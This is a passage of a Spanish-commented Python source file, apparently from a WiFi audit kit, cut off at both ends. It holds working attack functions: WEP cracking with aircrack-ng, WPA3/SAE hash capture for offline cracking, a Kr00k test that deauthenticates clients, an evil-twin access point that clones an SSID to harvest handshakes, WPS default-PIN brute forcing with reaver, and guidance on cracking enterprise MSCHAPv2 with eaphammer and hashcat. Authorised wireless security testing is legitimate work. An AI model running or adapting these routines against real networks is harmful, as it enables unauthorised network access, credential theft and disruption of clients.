    hasta ese momento): si tu máquina se reinicia o tu SSH cae a mitad del
    escaneo —típico en la Orange Pi Zero—, la lista parcial queda en un
    `wifi-escanear_parcial_*.log` (en disco: sobrevive al reinicio)
    reelegible con la opción 3. Con --guardar-en se fija la ruta del vuelco
    (el menú del auditor la usa para que el log final y el parcial sean el
    mismo fichero).
    """
    if not IFACE.fullmatch(interfaz):
        raise ValueError((t('wifi.wifi_escanear.invalid_interface', 'interfaz inválida')))
    if not 5 <= segundos <= 1200:
        raise ValueError((t('wifi.wifi_escanear.invalid_duration', 'segundos fuera de 5..1200')))
    if banda not in ("bg", "a", "abg"):
        raise ValueError((t('wifi.wifi_escanear.invalid_band', 'banda debe ser bg, a o abg')))
    if seco:
        print(('Plan: ' + t('wifi.wifi_escanear.plan', 'escanear con {value} (banda {detail}, {extra}s); activar monitor si hace falta y dejarlo activo; vuelco parcial cada 10 s y al interrumpir', value=interfaz, detail=banda, extra=segundos)))
        return 0
    if _modo_interfaz(interfaz) == "monitor":
        monitor = interfaz
    else:
        if interfaz not in _interfaces_wifi():
            raise ValueError((t('wifi.wifi_escanear.not_wifi', "'{value}' no es una interfaz WiFi; usa --listar", value=interfaz)))
        monitor = activar_monitor(interfaz, forzar)
    airodump = shutil.which("airodump-ng")
    if not airodump:
        raise ValueError((t('wifi.wifi_escanear.missing_tool', 'falta airodump-ng (paquete aircrack-ng)')))
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wifi_escanear.root_required', 'requiere sudo')))
    limitar_captura()
    _evento(f"wifi-escanear inicio: monitor={monitor} banda={banda} {segundos}s")
    if guardar_en:
        parcial = Path(guardar_en)
    else:
        parcial = _dir_listas() / f"wifi-escanear_parcial_{int(time.time())}.log"
    estado: dict = {"parar": False, "transcurrido": 0, "tmp": "",
                    "aps": -1, "ultimo": 0.0}

    def _interrumpir(_senal, _marco):
        estado["parar"] = True
        try:
            _vuelca(fuerza=True)
        except Exception:
            pass

    for senal in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        try:
            signal.signal(senal, _interrumpir)
        except (ValueError, OSError):
            pass

    def _vuelca(fuerza=False):
        # lista parcial al disco: sobrevive a caídas y reinicios (lo que hay
        # en el CSV de airodump es lo que se ha visto hasta ahora). Se escribe
        # al cambiar el número de APs vistos y como mucho cada 10 s
        if estado["tmp"] == "":
            return
        try:
            csvs = sorted(Path(estado["tmp"]).glob("scan-*.csv"))
            aps = _ap_del_csv(csvs[-1]) if csvs else []
            ahora = time.time()
            if (not fuerza and len(aps) == estado["aps"]
                    and ahora - estado["ultimo"] < 10):
                return
            estado["aps"] = len(aps)
            estado["ultimo"] = ahora
            parcial.parent.mkdir(parents=True, exist_ok=True)
            with open(parcial, "w", encoding="utf-8") as fh:
                fh.write(f"MONITOR {monitor}\n")
                for n, (mac, canal, nombre, potencia) in enumerate(aps, 1):
                    fh.write(f"AP {n} {mac} {canal} {potencia} {nombre}\n")
                fh.flush()
                os.fsync(fh.fileno())
        except OSError:
            pass

    with tempfile.TemporaryDirectory(prefix="kit-escaneo-") as tmp:
        estado["tmp"] = tmp
        proceso = subprocess.Popen(
            [airodump, "--band", banda, "--output-format", "csv",
             "--write-interval", "1", "-w", Path(tmp) / "scan", monitor],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            _vuelca(fuerza=True)  # el fichero existe desde el segundo 0
            while estado["transcurrido"] < segundos and not estado["parar"]:
                paso = min(10, segundos - estado["transcurrido"])
                for _ in range(paso):
                    if estado["parar"]:
                        break
                    subprocess.run(["sleep", "1"], check=False)
                    estado["transcurrido"] += 1
                    _vuelca()
            proceso.terminate()
            proceso.wait(timeout=15)
        finally:
            if proceso.poll() is None:
                proceso.kill()
        if estado["parar"]:
            print(('[i] ' + t('wifi.wifi_escanear.interrupted', 'escaneo interrumpido a los {value} s; lista parcial en {detail}', value=estado['transcurrido'], detail=parcial)))
            _evento(f"wifi-escanear INTERRUMPIDO a los {estado['transcurrido']} s; "
                    f"parcial en {parcial}")
        csvs = sorted(Path(tmp).glob("scan-*.csv"))
        if not csvs:
            if estado["parar"]:
                print((t('wifi.wifi_escanear.interrupted_empty', 'el escaneo se interrumpió antes de ver ninguna red; nada que guardar en {value}', value=parcial)))
                return 1
            _evento("wifi-escanear no creó CSV (¿interfaz monitor?)")
            raise ValueError((t('wifi.wifi_escanear.missing_csv', 'el escaneo no creó CSV; comprueba la interfaz monitor')))
        aps = _ap_del_csv(csvs[-1])
        # vuelco final con el CSV ya releído: si hubo interrupción, el del
        # handler pudo escribirse antes de que el CSV existiera
        _vuelca(fuerza=True)
    print(f"MONITOR {monitor}")
    _evento(f"wifi-escanear fin: {len(aps)} APs en {parcial}")
    if not aps:
        print((t('wifi.wifi_escanear.no_networks', 'No se vio ninguna red; prueba otra banda o más segundos')))
        return 1
    for numero, (mac, canal, nombre, potencia) in enumerate(aps, 1):
        print(f"AP {numero} {mac} {canal} {potencia} {nombre}")
    return 0


def wifi_wpsplinter(interfaz, ssid, salida=None, seco=False):
    """Huella activa WPSplinter (desbordamiento WPS en monitor Broadcom).

    Lanza el fingerprinter de Quentin Kaiser (third_party/broadcom-wps, MIT)
    contra un SSID: envía EAP fragmentados y clasifica el reensamblador del
    AP como LIKELY_VULNERABLE / LIKELY_NOT_VULNERABLE / INCONCLUSIVE. No
    explota nada ni tumba el AP; es una prueba pasiva-activa acotada.
    Requiere root, la interfaz en modo monitor y la librería scapy.
    """
    if not IFACE.fullmatch(interfaz):
        raise ValueError((t('wifi.wifi_wpsplinter.invalid_interface', 'interfaz inválida')))
    if not ssid or len(ssid.encode("utf-8")) > 32:
        raise ValueError((t('wifi.wifi_wpsplinter.invalid_ssid', 'SSID de 1 a 32 bytes')))
    script = Path(__file__).resolve().parent / "third_party" / "broadcom-wps" / "broadcom_fingerprint.py"
    if not script.is_file():
        raise ValueError((t('wifi.wifi_wpsplinter.missing_script', 'falta {value}', value=script)))
    if seco:
        print(('Plan: ' + t('wifi.wifi_wpsplinter.plan', "fingerprinter WPSplinter sobre '{value}' con {detail} (requiere root, monitor y scapy)", value=ssid, detail=interfaz)))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wifi_wpsplinter.root_required', 'requiere sudo')))
    if _modo_interfaz(interfaz) != "monitor":
        raise ValueError((t('wifi.wifi_wpsplinter.monitor_required', "{value} no está en modo monitor; usa wifi-monitor --accion activar o la opción 'Escaneo de objetivos'", value=interfaz)))
    try:
        import scapy  # noqa: F401
    except ImportError:
        raise ValueError((t('wifi.wifi_wpsplinter.missing_scapy', 'falta la librería scapy (python3 -m pip install --user --break-system-packages scapy)')))
    if salida:
        destino = Path(salida).expanduser()
    else:
        inicio = _home_usuario()
        usuario = os.environ.get("SUDO_USER")
        if usuario and os.geteuid() == 0:
            try:
                inicio = Path(pwd.getpwnam(usuario).pw_dir)
            except KeyError:
                pass
        destino = inicio / "capturas_wifi" / "wpsplinter"
    destino.mkdir(parents=True, exist_ok=True, mode=0o700)
    print((t('wifi.wifi_wpsplinter.evidence_path', 'Evidencias (pcap + JSON) en: {value}', value=destino)))
    try:
        subprocess.run(["iw", "dev", interfaz, "info"], capture_output=True,
                       timeout=5, check=True)
    except (OSError, subprocess.TimeoutExpired, subprocess.CalledProcessError):
        pass
    rc = subprocess.run([sys.executable, str(script), "--interface", interfaz,
                         "--ssid", ssid], cwd=destino, check=False).returncode
    usuario = os.environ.get("SUDO_USER")
    if usuario and os.geteuid() == 0:
        subprocess.run(["chown", "-R", usuario, str(destino)], capture_output=True,
                       timeout=15, check=False)
    if rc == 0:
        print((t('wifi.wifi_wpsplinter.conclusive', 'Veredicto concluyente: revisa result.json y el informe anterior.')))
    elif rc == 1:
        print((t('wifi.wifi_wpsplinter.inconclusive', 'Veredicto INCONCLUSIVE: el AP no respondió de forma clara; prueba con más duración o comprueba que anuncia WPS.')))
    else:
        print((t('wifi.wifi_wpsplinter.fingerprinter_error', 'El fingerprinter terminó con error (2): revisa SSID exacto e interfaz.')))
    return rc



def _carpeta_capturas(prefijo, salida=None):
    if salida or os.environ.get("AUDITOR_CAPTURAS_DIR"):
        base = Path(salida or os.environ["AUDITOR_CAPTURAS_DIR"])
    elif os.environ.get("SUDO_USER"):
        base = Path(pwd.getpwnam(os.environ["SUDO_USER"]).pw_dir) / "capturas_wifi"
    else:
        base = _home_usuario() / "capturas_wifi"
    if base.is_symlink():
        raise ValueError((t('wifi.carpeta_capturas.symlink_output', 'la salida no puede ser un enlace simbólico')))
    base.mkdir(parents=True, exist_ok=True)
    return Path(tempfile.mkdtemp(prefix=prefijo, dir=base))


def _ceder(carpeta):
    if os.environ.get("SUDO_UID") and os.environ.get("SUDO_GID"):
        uid, gid = int(os.environ["SUDO_UID"]), int(os.environ["SUDO_GID"])
        for ruta in carpeta.rglob("*"):
            os.chown(ruta, uid, gid)
        os.chown(carpeta, uid, gid)


def wep(interfaz, bssid, canal, segundos=90, seco=False):
    """Captura IVs con airodump y prueba el crackeo WEP con aircrack."""
    bssid = validar_objetivo(interfaz, bssid, canal)
    if not 15 <= segundos <= 900:
        raise ValueError((t('wifi.wep.invalid_duration', '--segundos debe estar entre 15 y 900')))
    if seco:
        print(('Plan: ' + t('wifi.wep.plan', '{value}s de IVs contra {detail} (canal {extra}) y crack con aircrack-ng -a 1', value=segundos, detail=bssid, extra=canal)))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wep.monitor_required', 'requiere sudo e interfaz en modo monitor')))
    airodump, aircrack = binario("airodump-ng"), binario("aircrack-ng")
    os.umask(0o077)
    carpeta = _carpeta_capturas("wep_")
    cap = carpeta / "ivs"
    try:
        with open(os.devnull, "wb") as nada:
            captura = subprocess.Popen(
                [airodump, "--bssid", bssid, "-c", str(canal), "-w", str(cap),
                 interfaz], stdout=nada, stderr=nada, preexec_fn=limitar_captura)
            try:
                captura.wait(timeout=segundos)
            except subprocess.TimeoutExpired:
                captura.terminate()
                captura.wait(timeout=15)
        pcap = Path(str(cap) + "-01.cap")
        if not pcap.is_file():
            print((t('wifi.wep.empty_capture', 'Captura WEP vacía: el AP no está en ese canal o no emite')))
            return 3
        crack = subprocess.run([aircrack, "-a", "1", "-b", bssid, str(pcap)],
                               capture_output=True, text=True, timeout=120,
                               check=False)
        hallado = "KEY FOUND" in crack.stdout
        informe = carpeta / "aircrack.txt"
        informe.write_text(crack.stdout + crack.stderr, encoding="utf-8")
        if hallado:
            for linea in crack.stdout.splitlines():
                if "KEY FOUND" in linea:
                    partes = linea.split("[")
                    hexkey = partes[1].split("]")[0] if len(partes) > 1 else ""
                    print((t('wifi.wep.key_report', 'Clave WEP hallada ({value} bytes): ver {detail}', value=len(hexkey.replace(':', '')) // 2, detail=informe)))
                    break
        else:
            print((t('wifi.wep.insufficient_ivs', 'Sin clave WEP: faltan IVs (reintenta con más segundos o genera tráfico con arpreplay)')))
        return 0 if hallado else 1
    finally:
        _ceder(carpeta)


def wpa3(interfaz, bssid, canal, segundos=60, seco=False):
    """Captura marcos SAE/EAPOL (WPA3) con hcxdumptool y los convierte a 22000."""
    bssid = validar_objetivo(interfaz, bssid, canal)
    if not 10 <= segundos <= 600:
        raise ValueError((t('wifi.wpa3.invalid_duration', '--segundos debe estar entre 10 y 600')))
    if seco:
        print(('Plan: ' + t('wifi.wpa3.plan', '{value}s de captura SAE/EAPOL de {detail} (canal {extra}) con hcxdumptool y conversión a 22000', value=segundos, detail=bssid, extra=canal)))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wpa3.monitor_required', 'requiere sudo e interfaz en modo monitor')))
    hcx, conversion = binario("hcxdumptool"), binario("hcxpcapngtool")
    os.umask(0o077)
    carpeta = _carpeta_capturas("wpa3_")
    try:
        cap = carpeta / "sae.pcapng"
        bitacora = carpeta / "hcxdumptool.log"
        orden = [hcx, "-i", interfaz, "-c",
                 f"{canal}{'a' if canal <= 14 else 'b'}"]
        if bssid:
            # hcxdumptool >= 6.x no tiene -o: el objetivo se fija con un
            # filtro BPF (wlan addr3), como recomienda su propia ayuda.
            tcpdump, filtro = binario("tcpdump"), carpeta / "objetivo.bpf"
            try:
                r = (subprocess.run([tcpdump, "-s", "1024", "-y",
                                     "IEEE802_11_RADIO", "-ddd",
                                     "wlan addr3 " + bssid],
                                    capture_output=True, text=True,
                                    timeout=15, check=False)
                     if tcpdump else None)
                if r and r.returncode == 0 and r.stdout.strip():
                    filtro.write_text(r.stdout)
                    orden += ["--bpf=" + str(filtro)]
            except (OSError, subprocess.SubprocessError):
                pass
        orden += ["-w", str(cap)]
        with open(os.devnull, "wb") as nada, bitacora.open("wb") as registro:
            subprocess.run(["timeout", "--signal=INT", "--kill-after=3s",
                            str(segundos)] + orden,
                           stdout=registro, stderr=nada,
                           check=False, preexec_fn=limitar_captura)
        sae = "sae" in bitacora.read_text(errors="replace").lower()
        hash_22000 = carpeta / "objetivo.22000"
        with open(os.devnull, "wb") as nada:
            subprocess.run([conversion, "-o", str(hash_22000), str(cap)],
                           stdout=nada, stderr=nada, timeout=60, check=False)
        lineas = (sum(1 for _ in hash_22000.open()) if hash_22000.is_file() else 0)
        print((t('wifi.wpa3.capture_summary', 'SAE observado: {value}; material 22000: {detail} hash(es); captura: {extra}', value=t('wifi.wpa3.yes', 'sí') if sae else t('wifi.wpa3.no', 'no'), detail=lineas, extra=cap)))
        if lineas:
            print(f"ARTEFACTO={hash_22000}")
            print((t('wifi.wpa3.crack_hint', 'Crackéalo con: auditor_generico.sh --tipo wifi {value}', value=hash_22000)))
        return 0 if lineas else 1
    finally:
        _ceder(carpeta)


def _restaurar_si_monitor(interfaz):
    """Si la gestionada desaparecio porque airmon-ng la renombro a <X>mon
    (p. ej. tras un escaneo con «escanear» en mitad del menu), desactivar
    el monitor y devolver el nombre base. Sin esto, evil-twin/capture
    fallaban con «wlpX no tiene phy80211»."""
    if Path(f"/sys/class/net/{interfaz}").exists():
        return interfaz
    if Path(f"/sys/class/net/{interfaz}mon").exists():
        print(('[i] ' + t('wifi.restaurar_si_monitor.monitor_cleanup', '{value} no existe (monitor {detail}mon activo). Desactivando el monitor...', value=interfaz, detail=interfaz)))
        subprocess.run(["airmon-ng", "stop", f"{interfaz}mon"],
                       capture_output=True)
        for _ in range(15):
            if Path(f"/sys/class/net/{interfaz}").exists():
                break
            time.sleep(1)
        subprocess.run(["systemctl", "start", "NetworkManager"],
                       capture_output=True)
        subprocess.run(["nmcli", "device", "connect", interfaz],
                       capture_output=True)
        return interfaz
    raise ValueError(
        (t('wifi.restaurar_si_monitor.missing_interface', 'la interfaz {value} no existe; si hay monitor activo desactiva antes ({detail}mon) o responde otra interfaz', value=interfaz, detail=interfaz)))


def kr00k(interfaz, bssid, canal, cliente=None, segundos=60, inyector=None,
          captura=None, seco=False):
    """Kr00k (CVE-2019-15122): tras una desasociación, un dispositivo
    vulnerable re-cifra sus tramas con la TK ALL-CERO. Se desautentica al
    cliente (si hay --inyector), se capturan N segundos de tramas suyas y se
    prueba a descifrar cada CCMP con clave cero validando el MIC. No hay hash
    offline: el veredicto es por dispositivo (fuga de keystream). Con
    --captura se analiza un pcap existente sin tocar el aire."""
    if cliente and not MAC.fullmatch(cliente.upper()):
        raise ValueError((t('wifi.kr00k.invalid_client', '--cliente debe ser una MAC tipo AA:BB:CC:DD:EE:FF')))
    if not 10 <= segundos <= 600:
        raise ValueError((t('wifi.kr00k.invalid_duration', '--segundos debe estar entre 10 y 600')))
    if captura is None:
        interfaz = interfaz or ""
        bssid = validar_objetivo(interfaz, bssid, canal)
    else:
        bssid = bssid.upper()
        if not MAC.fullmatch(bssid):
            raise ValueError((t('wifi.validar_objetivo.invalid_bssid', 'BSSID inválido')))
    cliente = cliente.upper() if cliente else None
    if seco:
        if captura:
            print(('Plan: ' + t('wifi.kr00k.plan_offline', 'probar clave CCMP cero en {value} (tramas de {detail})', value=captura, detail=cliente or bssid)))
        elif inyector:
            print(('Plan: ' + t('wifi.kr00k.plan', 'deauth a {detail} desde {extra} + {value}s de captura en {interf} y prueba de clave CCMP cero', value=segundos, detail=cliente or bssid, extra=inyector, interf=interfaz)))
        else:
            print(('Plan: ' + t('wifi.kr00k.plan_passive', 'captura pasiva de {value}s en {interf} (sin deauth) y prueba de clave CCMP cero de {detail}', value=segundos, interf=interfaz, detail=cliente or bssid)))
        return 0
    if captura:
        pcap = Path(captura)
        if not pcap.is_file():
            raise ValueError((t('wifi.kr00k.missing_capture', 'no existe la captura {value}', value=captura)))
        return _kr00k_informar(_kr00k_analizar(pcap, cliente), pcap)
    if os.geteuid() != 0:
        raise ValueError((t('wifi.kr00k.monitor_required', 'requiere sudo e interfaz en modo monitor (o usa --captura)')))
    airodump = binario("airodump-ng")
    os.umask(0o077)
    carpeta = _carpeta_capturas("kr00k_")
    try:
        if inyector:
            deauth(inyector, bssid, cliente, golpes=5, canal=canal)
        cap = carpeta / "kr00k"
        with open(os.devnull, "wb") as nada:
            proc = subprocess.Popen(
                [airodump, "--bssid", bssid, "-c", str(canal), "-w", str(cap),
                 interfaz], stdout=nada, stderr=nada,
                preexec_fn=limitar_captura)
            try:
                proc.wait(timeout=segundos)
            except subprocess.TimeoutExpired:
                proc.terminate()
                proc.wait(timeout=15)
        pcap = Path(str(cap) + "-01.cap")
        if not pcap.is_file():
            print((t('wifi.kr00k.empty_capture', 'captura Kr00k vacía: el AP no está en ese canal o no emite')))
            return 3
        return _kr00k_informar(_kr00k_analizar(pcap, cliente), pcap)
    finally:
        _ceder(carpeta)


def _kr00k_analizar(pcap, cliente=None):
    """(probadas, {mac_origen: tramas_con_clave_cero_valida})."""
    try:
        from ccmp import ccmp_descifrar
    except ImportError:
        raise ValueError((t('wifi.kr00k.missing_cryptography', 'falta el módulo python3 cryptography (paquete python3-cryptography)')))
    vulnerables = {}
    probadas = 0
    for trama in tramas_crudas(pcap):
        if trama[0] & 0x0C != 0x08 or not trama[1] & 0x40:
            continue                                   # datos protegidos
        origen = ":".join(f"{b:02X}" for b in trama[10:16])
        if cliente and origen != cliente:
            continue
        ok, _ = ccmp_descifrar(trama, bytes(16))
        probadas += 1
        if ok:
            vulnerables[origen] = vulnerables.get(origen, 0) + 1
    return probadas, vulnerables


def _kr00k_informar(resultado, pcap):
    probadas, vulnerables = resultado
    if vulnerables:
        detalle = ", ".join(f"{m} ({n})" for m, n in sorted(
            vulnerables.items()))
        print((t('wifi.kr00k.vulnerable', 'Kr00k VULNERABLE: tramas descifradas con clave CCMP cero (MIC OK) de: {value}; captura: {detail}', value=detalle, detail=pcap)))
        return 0
    if probadas:
        print((t('wifi.kr00k.no_detectado', 'Kr00k no detectado: {value} tramas protegidas probadas, ninguna descifra con clave cero (dispositivos sin la fuga o clave ya conocida)', value=probadas)))
        return 1
    print((t('wifi.kr00k.sin_tramas', 'sin tramas de datos protegidas del objetivo en la captura; prueba con más segundos o con --cliente')))
    return 3


def evil_twin(interfaz, ssid, canal=1, segundos=60, seco=False, clave=None):
    """Clon (abierto o WPA2-PSK con --clave) del SSID con hostapd+dnsmasq;
    cuenta qué clientes se asocian. Con clave el clon anuncia el mismo
    cifrado que el original: los clientes con la red guardada intentan el
    4-way handshake contra nosotros y M1+M2 son crackables offline aunque
    no conozcamos la PSK (el M3 nuestro fallará y el cliente reintentará).
    ieee80211w=0: el clon NUNCA negocia PMF, aunque el AP real lo tenga."""
    if not ssid or len(ssid) > 32:
        raise ValueError((t('wifi.evil_twin.invalid_ssid', '--ssid debe tener 1-32 caracteres')))
    if clave is not None and not 8 <= len(clave) <= 63:
        raise ValueError((t('wifi.evil_twin.invalid_clave', '--clave debe tener 8-63 caracteres')))
    if not 10 <= segundos <= 600:
        raise ValueError((t('wifi.evil_twin.invalid_duration', '--segundos debe estar entre 10 y 600')))
    if seco:
        plan = t('wifi.evil_twin.plan_wpa', "AP WPA2-PSK '{value}' canal {detail} por {extra}s en {context} (sin PMF; handshakes entrantes convertibles offline)", value=ssid, detail=canal, extra=segundos, context=interfaz) if clave else t('wifi.evil_twin.plan', "AP abierto '{value}' canal {detail} por {extra}s en {context}; se perderá el WiFi durante la prueba y se contarán las asociaciones entrantes", value=ssid, detail=canal, extra=segundos, context=interfaz)
        print(('Plan: ' + plan))
        return 0
    interfaz = _restaurar_si_monitor(interfaz)
    modo = _modo_interfaz(interfaz)
    if modo != "managed":
        raise ValueError((t('wifi.evil_twin.managed_required', '{value} está en modo {detail}; evil-twin usa la interfaz en managed (sin monitor)', value=interfaz, detail=modo)))
    if os.geteuid() != 0:
        raise ValueError((t('wifi.evil_twin.root_required', 'requiere sudo')))
    hostapd = binario("hostapd")
    dnsmasq = binario("dnsmasq")
    hostapd_cli = binario("hostapd_cli")
    carpeta = _carpeta_capturas("eviltwin_")
    conf = carpeta / "hostapd.conf"
    conf.write_text(
        f"interface={interfaz}\ndriver=nl80211\nssid={ssid}\n"
        f"hw_mode={'g' if canal <= 14 else 'a'}\nchannel={canal}\n"
        "ieee80211n=1\nwmm_enabled=0\n"
        + (f"auth_algs=1\nwpa=2\nwpa_passphrase={clave}\n"
           "wpa_key_mgmt=WPA-PSK\nrsn_pairwise=CCMP\nieee80211w=0\n"
           if clave else ""), encoding="utf-8")
    pids = []
    nmcli = shutil.which("nmcli") or shutil.which("nmcli", path="/usr/bin")
    try:
        with open(os.devnull, "wb") as nada:
            if nmcli:
                subprocess.run([nmcli, "device", "set", interfaz, "managed",
                                "off"], stdout=nada, stderr=nada, timeout=15,
                               check=False)
            subprocess.run(["ip", "link", "set", interfaz, "down"],
                           stdout=nada, stderr=nada, timeout=15, check=False)
        subprocess.run(["ip", "addr", "add", "192.168.250.1/24", "dev", interfaz],
                       check=False, capture_output=True, timeout=10)
        with open(os.devnull, "wb") as nada:
            subprocess.run([hostapd, "-B", "-P", str(carpeta / "hostapd.pid"),
                            str(conf)], stdout=nada, stderr=nada, timeout=30,
                           check=True)
            subprocess.run([dnsmasq, "-u", "root", "-i", interfaz,
                            "--pid-file=" + str(carpeta / "dnsmasq.pid"),
                            "--port=0", "--no-resolv",
                            f"--dhcp-range=192.168.250.50,192.168.250.150,12h",
                            "--dhcp-leasefile=" + str(carpeta / "dnsmasq.leases")],
                           stdout=nada, stderr=nada, timeout=30, check=True)
        time.sleep(segundos)
        asociados = set()
        estacion = subprocess.run(
            [hostapd_cli, "-i", interfaz, "-p", "/var/run/hostapd", "sta_first",
             interfaz], capture_output=True, text=True, timeout=10, check=False)
        actual = estacion.stdout.strip()
        while actual and actual.upper() != "FAIL" and len(asociados) < 64:
            asociados.add(actual)
            estacion = subprocess.run(
                [hostapd_cli, "-i", interfaz, "-p", "/var/run/hostapd",
                 "sta_next", f"{actual} {interfaz}"], capture_output=True,
                text=True, timeout=10, check=False)
            actual = estacion.stdout.strip()
        leases = (carpeta / "dnsmasq.leases")
        alquilados = (sum(1 for _ in leases.open()) if leases.is_file() else 0)
        for mac in sorted(asociados):
            print((t('wifi.evil_twin.associated', 'asociado: {value}xx:xx:xx:{detail}', value=mac[:8], detail=mac[-5:])))
        print((t('wifi.evil_twin.clone_summary', 'Dispositivos que se unieron al clon: {value} (DHCP concedido: {detail})', value=len(asociados), detail=alquilados)))
        return 0 if asociados else 1
    finally:
        for nombre in ("hostapd.pid", "dnsmasq.pid"):
            archivo = carpeta / nombre
            if archivo.is_file():
                try:
                    os.kill(int(archivo.read_text().strip()), signal.SIGTERM)
                except (ProcessLookupError, ValueError):
                    pass
        subprocess.run(["ip", "addr", "del", "192.168.250.1/24", "dev", interfaz],
                       check=False, capture_output=True, timeout=10)
        with open(os.devnull, "wb") as nada:
            subprocess.run(["ip", "link", "set", interfaz, "down"],
                           stdout=nada, stderr=nada, timeout=15, check=False)
            if nmcli:
                subprocess.run([nmcli, "device", "set", interfaz, "managed",
                                "on"], stdout=nada, stderr=nada, timeout=15,
                               check=False)
        _ceder(carpeta)


def enterprise(interfaz, banda="abg", segundos=20, forzar=False, seco=False):
    """Detección de APs 802.1X (AUTH=MGT) y guía para eaphammer."""
    if seco:
        print(('Plan: ' + t('wifi.enterprise.plan', '{value}s de escaneo y filtrado de APs con AUTH=MGT (empresa) en banda {detail}', value=segundos, detail=banda)))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('wifi.enterprise.monitor_required', 'requiere sudo e interfaz en modo monitor')))
    airodump = binario("airodump-ng")
    os.umask(0o077)
    carpeta = _carpeta_capturas("mgt_")
    try:
        cap = carpeta / "barrido"
        with open(os.devnull, "wb") as nada:
            proceso = subprocess.Popen(
                [airodump, "-w", str(cap), "--output-format", "csv", "-a",
                 banda.upper(), interfaz], stdout=nada, stderr=nada,
                preexec_fn=limitar_captura)
            try:
                proceso.wait(timeout=segundos)
            except subprocess.TimeoutExpired:
                proceso.terminate()
                proceso.wait(timeout=15)
        csv = Path(str(cap) + "-01.csv")
        mgt = []
        if csv.is_file():
            for linea in csv.read_text(errors="replace").splitlines():
                campos = linea.split(",")
                if len(campos) > 13 and campos[0].count(":") == 5 \
                        and campos[7].strip() == "MGT":
                    mgt.append((campos[0], campos[3].strip(), campos[13].strip()))
        if mgt:
            for bssid, canal, essid in mgt:
                print((t('wifi.enterprise.enterprise_ap', "AP 802.1X: {value} canal {detail} ESSID '{extra}'", value=bssid, detail=canal, extra=essid.strip())))
            print((t('wifi.enterprise.attack_hint', 'Ataque típico: eaphammer (hostapd-wpe + Evil Twin) para capturar MSCHAPv2 y crackearlo con hashcat -m 5500')))
            if not shutil.which("eaphammer"):
                print((t('wifi.enterprise.missing_tool', 'eaphammer no está instalado: git clone https://github.com/securestate/eaphammer && ./eaphammer --cert-wizard (fuera del ámbito acotado del kit)')))
            return 0
        print((t('wifi.enterprise.no_enterprise_aps', 'Sin APs 802.1X (AUTH=MGT) en el barrido: el entorno es SOHO personal, el ataque enterprise no aplica')))
        return 1
    finally:
        _ceder(carpeta)


def krack(seco=False):
    """Comprobación lado cliente: versiones de wpa_supplicant/hostapd vs KRACK y FragAttacks."""
    if seco:
        print(('Plan: ' + t('wifi.krack.plan', 'leer versiones locales de wpa_supplicant y hostapd y compararlas con los parches de KRACK (2.7) y FragAttacks (2.10)')))
        return 0
    objetivos = {"wpa_supplicant": ("/usr/sbin/wpa_supplicant", "-v", "2.7",
                                    (t('wifi.krack.supplicant_patch', 'KRACK (2017) se parcheó en 2.7'))),
                 "hostapd": ("/usr/sbin/hostapd", "-v", "2.7",
                             (t('wifi.krack.ap_patch', 'KRACK en el AP se parcheó en 2.7')))}
    saneados = 0
    for nombre, (ruta, flag, minimo, nota) in objetivos.items():
        if not Path(ruta).exists():
            print((t('wifi.krack.not_installed', '{value}: no instalado — no aplica', value=nombre)))
            saneados += 1
            continue
        try:
            salida = subprocess.run([ruta, flag], capture_output=True, text=True,
                                    timeout=10, check=False)
            salida = salida.stdout + salida.stderr  # hostapd -v escribe por stderr
        except OSError:
            print((t('wifi.krack.execution_failed', '{value}: no se pudo ejecutar — inconcluso', value=nombre)))
            continue
        version = ""
        for token in salida.replace("v", " ").split():
            if token[:1].isdigit() and "." in token:
                version = token
                break
        try:
            actual = tuple(int(x) for x in version.split(".")[:2])
            umbral = tuple(int(x) for x in minimo.split("."))
        except ValueError:
            print((t('wifi.krack.version_unknown', '{value}: versión ilegible — inconcluso', value=nombre)))
            continue
        estado = (t('wifi.krack.patched', 'parcheado')) if actual >= umbral else "VULNERABLE"
        print(f"{nombre} {version}: {estado} — {nota}")
        if actual >= umbral:
            saneados += 1
    print((t('wifi.krack.fragattacks_advice', 'FragAttacks (2021) exige además el kernel y el stack Bluetooth al día: mantén las actualizaciones de Debian; la prueba activa (client-attack de KRACK, demo_*.py de FragAttacks) ataca a los CLIENTES, no al AP, y queda fuera del ámbito acotado del kit')))
    print((t('wifi.krack.target_notice', 'IMPORTANTE sobre el objetivo: KRACK se prueba CONTRA el supplicant del dispositivo que se conecta. Comprobarte a ti mismo solo dice si TU portátil está parcheado (y sí, lo estás: es el emisor y el receptor a la vez). Para una prueba activa hay que elegir OTRO objetivo: esta máquina emite un AP con hostapd (wifi-evil-twin) y el dispositivo elegido (un móvil o tablet antiguos sin parchear) se conecta a él; el parche que importa es el del cliente atacado, no el del emisor')))
    return 0 if saneados == len(objetivos) else 1


def wps_pins(interfaz, bssid, canal, limite=10, seco=False):
    """Prueba los PINes WPS por defecto conocidos de fabricantes."""
    bssid = validar_objetivo(interfaz, bssid, canal)
    lista = Path(__file__).resolve().parent / "wordlists" / "wps_pins_fabricante.txt"
    if not lista.is_file():
        raise ValueError((t('wifi.wps_pins.missing_list', 'falta {value}', value=lista)))
    pines = [linea.strip() for linea in lista.read_text().splitlines()
             if linea.strip() and not linea.startswith("#")]
    limite = max(1, min(int(limite), len(pines)))
    if seco:
        print(('Plan: ' + t('wifi.wps_pins.plan', 'hasta {value} PINes por defecto ({detail} en el diccionario) contra {extra}, canal {context}', value=limite, detail=len(pines), extra=bssid, context=canal)))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wps_pins.monitor_required', 'requiere sudo e interfaz en modo monitor')))
    reaver = binario("reaver")
    os.umask(0o077)
    carpeta = _carpeta_capturas("wpspins_")
    try:
        for indice, pin in enumerate(pines[:limite], 1):
            ruta_log = carpeta / f"pin_{indice}.log"
            registro = open(ruta_log, "w", encoding="utf-8")
            with registro:
                try:
                    proceso = subprocess.run(
                        [reaver, "-i", interfaz, "-b", bssid, "-c", str(canal),
                         "-p", pin, "-e", "-d", "5", "-vv", "-L"],
                        stdout=registro, stderr=subprocess.STDOUT, timeout=90,
                        check=False, cwd=carpeta, preexec_fn=limitar_log)
                except subprocess.TimeoutExpired:
                    proceso = None
            texto = ruta_log.read_text(errors="replace")
            if proceso is not None and ("PIN Verified" in texto
